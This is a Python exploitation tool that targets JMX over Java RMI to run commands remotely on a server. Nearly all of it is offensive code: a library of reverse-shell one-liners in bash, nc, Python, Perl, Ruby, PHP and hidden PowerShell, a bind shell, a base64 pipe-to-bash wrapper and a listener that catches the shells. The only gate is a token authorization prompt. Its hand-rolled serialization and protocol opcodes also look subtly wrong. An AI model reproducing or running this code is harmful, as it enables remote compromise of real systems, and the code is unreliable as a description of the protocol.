#!/usr/bin/env python3
"""
JMX RMI Shell Exploitation Framework
Fixed version - no syntax errors

WARNING: For authorized testing only!
"""

import socket
import struct
import subprocess
import base64
import os
import time
import sys
import threading
import json
from typing import Optional, Tuple, Dict, List

# ============================================================================
# Constants
# ============================================================================

RMI_MAGIC = b'\x4a\x52\x4d\x49'
RMI_VERSION = b'\x00\x02'
RMI_PROTOCOL = b'\x4b'

STREAM_MAGIC = b'\xac\xed'
STREAM_VERSION = b'\x00\x05'

TC_NULL = 0x70
TC_STRING = 0x74
TC_OBJECT = 0x73
TC_CLASSDESC = 0x72
TC_BLOCKDATA = 0x77
TC_ENDBLOCKDATA = 0x78

REGISTRY_LOOKUP = 2

JMX_CONNECTION_REQUEST = 0x01
JMX_CONNECTION_RESPONSE = 0x02
JMX_MESSAGE = 0x05
JMX_MESSAGE_RESPONSE = 0x06

OP_INVOKE = 0x03
OP_GET_ATTRIBUTE = 0x01
OP_QUERY_NAMES = 0x08

# ============================================================================
# Java Serialization
# ============================================================================

class JavaSerializer:
    def __init__(self):
        self.output = bytearray()
        
    def serialize(self, obj) -> bytes:
        self.output = bytearray()
        self.output.extend(STREAM_MAGIC)
        self.output.extend(STREAM_VERSION)
        self._write_object(obj)
        return bytes(self.output)
        
    def _write_object(self, obj):
        if obj is None:
            self.output.append(TC_NULL)
        elif isinstance(obj, str):
            data = obj.encode('utf-8')
            self.output.append(TC_STRING)
            self.output.extend(struct.pack('>H', len(data)))
            self.output.extend(data)
        elif isinstance(obj, int):
            self._write_class_desc("java.lang.Integer")
            self.output.append(TC_OBJECT)
            self.output.append(TC_BLOCKDATA)
            self.output.extend(struct.pack('B', 4))
            self.output.extend(struct.pack('>I', obj))
            self.output.append(TC_ENDBLOCKDATA)
        elif isinstance(obj, list):
            self.output.append(0x75)
            self._write_class_desc("[Ljava.lang.Object;")
            self.output.extend(struct.pack('>I', len(obj)))
            for item in obj:
                self._write_object(item)
            self.output.append(TC_ENDBLOCKDATA)
        elif isinstance(obj, dict):
            self._write_class_desc("java.util.HashMap")
            self.output.append(TC_OBJECT)
            for k, v in obj.items():
                self._write_object(k)
                self._write_object(v)
            self.output.append(TC_ENDBLOCKDATA)
        elif hasattr(obj, '__class__') and obj.__class__.__name__ == 'JMXObjectName':
            self._write_class_desc("javax.management.ObjectName")
            self.output.append(TC_OBJECT)
            self._write_object(str(obj))
            self.output.append(TC_ENDBLOCKDATA)
        else:
            class_name = obj.__class__.__name__
            self._write_class_desc(class_name)
            self.output.append(TC_OBJECT)
            self.output.append(TC_ENDBLOCKDATA)
            
    def _write_class_desc(self, class_name: str):
        self.output.append(TC_CLASSDESC)
        name_bytes = class_name.encode('utf-8')
        self.output.extend(struct.pack('>H', len(name_bytes)))
        self.output.extend(name_bytes)
        self.output.extend(struct.pack('>Q', 0x1234567890ABCDEF))
        self.output.append(0x02)
        self.output.extend(struct.pack('>H', 0))
        self.output.append(TC_ENDBLOCKDATA)
        self.output.append(TC_NULL)

# ============================================================================
# JMXObjectName
# ============================================================================

class JMXObjectName:
    def __init__(self, domain: str, properties: dict = None):
        self.domain = domain
        self.properties = properties or {}
        
    def __str__(self):
        if not self.properties:
            return self.domain
        props = ','.join(f"{k}={v}" for k, v in self.properties.items())
        return f"{self.domain}:{props}"
        
    @classmethod
    def from_string(cls, name: str):
        if ':' not in name:
            return cls(name)
        domain, props_str = name.split(':', 1)
        props = {}
        for p in props_str.split(','):
            if '=' in p:
                k, v = p.split('=', 1)
                props[k.strip()] = v.strip()
        return cls(domain.strip(), props)
        
    @classmethod
    def runtime(cls):
        return cls.from_string("java.lang:type=Runtime")
        
    @classmethod
    def mbean_server(cls):
        return cls.from_string("JMImplementation:type=MBeanServerDelegate")

# ============================================================================
# RMI Client
# ============================================================================

class RMIClient:
    def __init__(self, host: str, port: int = 1099, timeout: int = 10):
        self.host = host
        self.port = port
        self.timeout = timeout
        self.sock = None
        self.serializer = JavaSerializer()
        
    def connect(self) -> bool:
        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.settimeout(self.timeout)
            self.sock.connect((self.host, self.port))
            
            # RMI handshake
            self.sock.send(RMI_MAGIC + RMI_VERSION + RMI_PROTOCOL)
            
            response = self.sock.recv(4)
            if len(response) != 4 or response[0] != 0x4e:
                return False
                
            self.sock.recv(2)
            return True
            
        except Exception as e:
            print(f"[!] RMI error: {e}")
            return False
            
    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except:
                pass
            self.sock = None
            
    def send_request(self, data: bytes) -> Optional[bytes]:
        if not self.sock:
            return None
            
        try:
            self.sock.send(struct.pack('>I', len(data)) + data)
            
            resp_len_data = self.sock.recv(4)
            if len(resp_len_data) != 4:
                return None
                
            resp_len = struct.unpack('>I', resp_len_data)[0]
            
            response = bytearray()
            while len(response) < resp_len:
                chunk = self.sock.recv(min(4096, resp_len - len(response)))
                if not chunk:
                    break
                response.extend(chunk)
                
            return bytes(response)
            
        except Exception as e:
            print(f"[!] Send error: {e}")
            return None
            
    def lookup(self, name: str) -> Optional[bytes]:
        try:
            call = bytearray()
            call.append(0x50)
            call.extend(struct.pack('>I', 0))
            call.append(0x01)
            call.extend(struct.pack('>I', REGISTRY_LOOKUP))
            
            name_data = self.serializer.serialize(name)
            call.extend(name_data)
            
            return self.send_request(bytes(call))
            
        except Exception as e:
            print(f"[!] Lookup error: {e}")
            return None

# ============================================================================
# JMX Connection
# ============================================================================

class JMXConnection:
    def __init__(self, host: str, port: int = 1099, jmx_name: str = 'pwned'):
        self.host = host
        self.port = port
        self.jmx_name = jmx_name
        self.rmi = None
        self.connected = False
        self.serializer = JavaSerializer()
        
    def connect(self) -> bool:
        print(f"[*] Connecting to {self.host}:{self.port}")
        
        try:
            self.rmi = RMIClient(self.host, self.port)
            if not self.rmi.connect():
                return False
                
            print("[+] RMI connected")
            
            stub = self.rmi.lookup(self.jmx_name)
            if not stub:
                print("[-] JMX binding not found")
                return False
                
            print("[+] JMX stub found")
            
            # Send connection request
            conn_req = self._create_connection_request()
            response = self.rmi.send_request(conn_req)
            
            if response and len(response) > 0 and response[0] == JMX_CONNECTION_RESPONSE:
                self.connected = True
                print("[+] JMX connected!")
                return True
                
            print("[-] Connection failed")
            return False
            
        except Exception as e:
            print(f"[!] Error: {e}")
            return False
            
    def close(self):
        self.connected = False
        if self.rmi:
            self.rmi.close()
            
    def _create_connection_request(self) -> bytes:
        data = bytearray()
        data.append(JMX_CONNECTION_REQUEST)
        data.extend(struct.pack('>I', 0))
        return bytes(data)
        
    def _create_message(self, operation: int, params: list) -> bytes:
        data = bytearray()
        data.append(JMX_MESSAGE)
        
        payload = {
            'operation': operation,
            'params': params
        }
        
        serialized = self.serializer.serialize(payload)
        data.extend(struct.pack('>I', len(serialized)))
        data.extend(serialized)
        
        return bytes(data)
        
    def invoke(self, object_name, operation: str, 
               params: list = None, signature: list = None) -> Optional[bytes]:
        if not self.connected:
            return None
            
        params = params or []
        signature = signature or []
        
        try:
            request = self._create_message(OP_INVOKE, [
                object_name,
                operation,
                params,
                signature
            ])
            
            response = self.rmi.send_request(request)
            if response and len(response) > 0 and response[0] == JMX_MESSAGE_RESPONSE:
                data_len = struct.unpack('>I', response[1:5])[0]
                if len(response) >= 5 + data_len:
                    return response[5:5+data_len]
                    
            return None
            
        except Exception as e:
            print(f"[!] Invoke error: {e}")
            return None
            
    def exec_command(self, command: str) -> Tuple[bool, str]:
        """Execute command via Runtime.exec()"""
        try:
            runtime = JMXObjectName.runtime()
            
            result = self.invoke(
                runtime,
                "exec",
                [command],
                ["java.lang.String"]
            )
            
            if result is not None:
                return True, f"Command executed: {command}"
            return False, "Execution failed"
            
        except Exception as e:
            return False, str(e)

# ============================================================================
# Shell Payloads
# ============================================================================

class ShellPayloads:
    @staticmethod
    def reverse_bash(ip: str, port: int) -> str:
        return f"bash -i >& /dev/tcp/{ip}/{port} 0>&1"
    
    @staticmethod
    def reverse_nc(ip: str, port: int) -> str:
        return f"nc -e /bin/sh {ip} {port}"
    
    @staticmethod
    def reverse_python(ip: str, port: int) -> str:
        return (f"python3 -c 'import socket,subprocess,os;"
                f"s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
                f"s.connect((\"{ip}\",{port}));"
                f"os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);"
                f"os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'")
    
    @staticmethod
    def reverse_perl(ip: str, port: int) -> str:
        return (f"perl -e 'use Socket;"
                f"$i=\"{ip}\";$p={port};"
                f"socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
                f"if(connect(S,sockaddr_in($p,inet_aton($i)))){{"
                f"open(STDIN,\">&S\");open(STDOUT,\">&S\");"
                f"open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'")
    
    @staticmethod
    def reverse_ruby(ip: str, port: int) -> str:
        return (f"ruby -rsocket -e '"
                f"f=TCPSocket.open(\"{ip}\",{port}).to_i;"
                f"exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'")
    
    @staticmethod
    def reverse_php(ip: str, port: int) -> str:
        return (f"php -r '$sock=fsockopen(\"{ip}\",{port});"
                f"exec(\"/bin/sh -i <&3 >&3 2>&3\");'")
    
    @staticmethod
    def reverse_powershell(ip: str, port: int) -> str:
        return (f'powershell -NoP -NonI -W Hidden -Exec Bypass -Command '
                f'"$c=New-Object System.Net.Sockets.TCPClient(\"{ip}\",{port});'
                f'$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};'
                f'while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;'
                f'$d=(New-Object -TypeName System.Text.ASCIIEncoding).'
                f'GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );'
                f'$sb2=$sb+\"PS \"+(pwd).Path+\"> \";'
                f'$sbt=([text.encoding]::ASCII).GetBytes($sb2);'
                f'$s.Write($sbt,0,$sbt.Length);$s.Flush()}};$c.Close()"')
    
    @staticmethod
    def bind_python(port: int) -> str:
        return (f"python3 -c 'import socket,subprocess,os;"
                f"s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
                f"s.bind((\"0.0.0.0\",{port}));s.listen(1);"
                f"conn,addr=s.accept();"
                f"os.dup2(conn.fileno(),0);os.dup2(conn.fileno(),1);"
                f"os.dup2(conn.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'")
    
    @staticmethod
    def base64_encode(command: str) -> str:
        encoded = base64.b64encode(command.encode()).decode()
        return f"echo {encoded} | base64 -d | bash"

# ============================================================================
# Reverse Shell Listener
# ============================================================================

class ShellListener:
    def __init__(self, port: int):
        self.port = port
        self.sock = None
        
    def start(self):
        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.sock.bind(('0.0.0.0', self.port))
            self.sock.listen(1)
            
            print(f"\n[*] Listening on port {self.port}")
            print("[*] Waiting for connection...")
            
            conn, addr = self.sock.accept()
            print(f"[+] Connection from {addr[0]}:{addr[1]}")
            
            conn.send(b"\n[+] Shell connected!\n$ ")
            
            while True:
                try:
                    cmd = input("$ ").strip()
                    if cmd.lower() in ['exit', 'quit']:
                        conn.send(b"exit\n")
                        break
                    conn.send((cmd + "\n").encode())
                    
                    output = b""
                    while True:
                        try:
                            conn.settimeout(0.5)
                            data = conn.recv(4096)
                            if not data:
                                break
                            output += data
                            if b"$ " in data or b"# " in data or b"> " in data:
                                break
                        except socket.timeout:
                            break
                    conn.settimeout(None)
                    
                    if output:
                        print(output.decode('utf-8', errors='ignore'), end='')
                    else:
                        break
                        
                except KeyboardInterrupt:
                    print("\n[!] Interrupted")
                    break
                except:
                    break
                    
        except Exception as e:
            print(f"[!] Listener error: {e}")
        finally:
            if self.sock:
                try:
                    self.sock.close()
                except:
                    pass

# ============================================================================
# Main Exploit Class
# ============================================================================

class JMXShellExploit:
    def __init__(self, host: str, port: int = 1099, jmx_name: str = 'pwned'):
        self.host = host
        self.port = port
        self.jmx_name = jmx_name
        self.jmx = None
        self.payloads = ShellPayloads()
        
    def connect(self) -> bool:
        self.jmx = JMXConnection(self.host, self.port, self.jmx_name)
        return self.jmx.connect()
        
    def close(self):
        if self.jmx:
            self.jmx.close()
            
    def get_reverse_shell(self, ip: str, port: int, method: str = 'python') -> bool:
        print(f"\n[*] Reverse shell to {ip}:{port} (method: {method})")
        
        methods = {
            'bash': self.payloads.reverse_bash,
            'nc': self.payloads.reverse_nc,
            'python': self.payloads.reverse_python,
            'perl': self.payloads.reverse_perl,
            'ruby': self.payloads.reverse_ruby,
            'php': self.payloads.reverse_php,
            'powershell': self.payloads.reverse_powershell
        }
        
        if method not in methods:
            print(f"[-] Unknown method: {method}")
            return False
            
        payload = methods[method](ip, port)
        
        # Try direct execution
        success, output = self.jmx.exec_command(payload)
        if success:
            print("[+] Reverse shell sent!")
            return True
            
        # Try encoded version
        encoded = self.payloads.base64_encode(payload)
        success, output = self.jmx.exec_command(encoded)
        if success:
            print("[+] Reverse shell sent (encoded)!")
            return True
            
        # Try alternative methods
        for m in ['bash', 'perl', 'ruby', 'php']:
            if m != method:
                print(f"[*] Trying {m}...")
                payload = methods[m](ip, port)
                success, _ = self.jmx.exec_command(payload)
                if success:
                    print(f"[+] Reverse shell sent ({m})!")
                    return True
                    
        print("[-] All methods failed")
        return False
        
    def get_bind_shell(self, port: int) -> bool:
        print(f"\n[*] Creating bind shell on port {port}")
        
        payload = self.payloads.bind_python(port)
        success, output = self.jmx.exec_command(payload)
        
        if success:
            print(f"[+] Bind shell created on port {port}")
            print(f"[*] Connect: nc {self.host} {port}")
            return True
            
        print("[-] Bind shell failed")
        return False
        
    def interactive_shell(self):
        print("\n" + "="*60)
        print("JMX Shell Exploitation Framework")
        print("="*60)
        print("\nCommands:")
        print("  reverse <ip> <port> [method]  - Get reverse shell")
        print("  bind <port>                    - Create bind shell")
        print("  exec <cmd>                     - Execute command")
        print("  check                          - Check connection")
        print("  help                           - Help")
        print("  exit                           - Exit")
        print("="*60 + "\n")
        
        while True:
            try:
                cmd = input("jmx> ").strip()
                if not cmd:
                    continue
                    
                parts = cmd.split()
                cmd_lower = parts[0].lower()
                
                if cmd_lower == "exit":
                    break
                    
                elif cmd_lower == "help":
                    print("Commands: reverse, bind, exec, check, help, exit")
                    
                elif cmd_lower == "check":
                    print(f"[+] Connected: {self.jmx.connected}")
                    print(f"[+] Target: {self.host}:{self.port}")
                    print(f"[+] JMX Name: {self.jmx_name}")
                    
                elif cmd_lower == "exec":
                    if len(parts) < 2:
                        print("[-] Usage: exec <command>")
                        continue
                    command = ' '.join(parts[1:])
                    success, output = self.jmx.exec_command(command)
                    print(f"[+] Success: {success}")
                    print(f"[+] Output: {output}")
                    
                elif cmd_lower == "reverse":
                    if len(parts) < 3:
                        print("[-] Usage: reverse <ip> <port> [method]")
                        print("    Methods: bash, nc, python, perl, ruby, php")
                        continue
                    ip = parts[1]
                    port = int(parts[2])
                    method = parts[3] if len(parts) > 3 else "python"
                    
                    # Start listener in background
                    listener = ShellListener(port)
                    thread = threading.Thread(target=listener.start)
                    thread.daemon = True
                    thread.start()
                    
                    time.sleep(1)
                    self.get_reverse_shell(ip, port, method)
                    
                elif cmd_lower == "bind":
                    if len(parts) < 2:
                        print("[-] Usage: bind <port>")
                        continue
                    port = int(parts[1])
                    self.get_bind_shell(port)
                    
                else:
                    print(f"[-] Unknown: {cmd}")
                    
            except KeyboardInterrupt:
                print("\n[!] Interrupted")
                break
            except Exception as e:
                print(f"[!] Error: {e}")

# ============================================================================
# Main
# ============================================================================

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description='JMX RMI Shell Exploitation')
    parser.add_argument('host', help='Target host')
    parser.add_argument('port', type=int, nargs='?', default=1099,
                       help='RMI port (default: 1099)')
    parser.add_argument('jmx_name', nargs='?', default='pwned',
                       help='JMX binding name (default: pwned)')
    parser.add_argument('-r', '--reverse', help='Reverse shell (ip:port)')
    parser.add_argument('-b', '--bind', type=int, help='Bind shell port')
    parser.add_argument('-c', '--command', help='Execute single command')
    parser.add_argument('-m', '--method', default='python',
                       help='Shell method (bash,nc,python,perl,ruby,php)')
    
    args = parser.parse_args()
    
    print("\n" + "!"*60)
    print("WARNING: For authorized security testing only!")
    print("!"*60 + "\n")
    
    confirm = input("Authorization? (yes/no): ").strip().lower()
    if confirm != 'yes':
        print("Exiting.")
        sys.exit(0)
        
    exploit = JMXShellExploit(args.host, args.port, args.jmx_name)
    
    try:
        if not exploit.connect():
            print("[-] Connection failed")
            sys.exit(1)
            
        if args.reverse:
            ip, port = args.reverse.split(':')
            port = int(port)
            exploit.get_reverse_shell(ip, port, args.method)
            
        elif args.bind:
            exploit.get_bind_shell(args.bind)
            
        elif args.command:
            success, output = exploit.jmx.exec_command(args.command)
            print(f"[+] Success: {success}")
            print(f"[+] Output: {output}")
            
        else:
            exploit.interactive_shell()
            
    except KeyboardInterrupt:
        print("\n[!] Interrupted")
    except Exception as e:
        print(f"[!] Error: {e}")
    finally:
        exploit.close()
        print("[+] Disconnected")

if __name__ == '__main__':
    main()
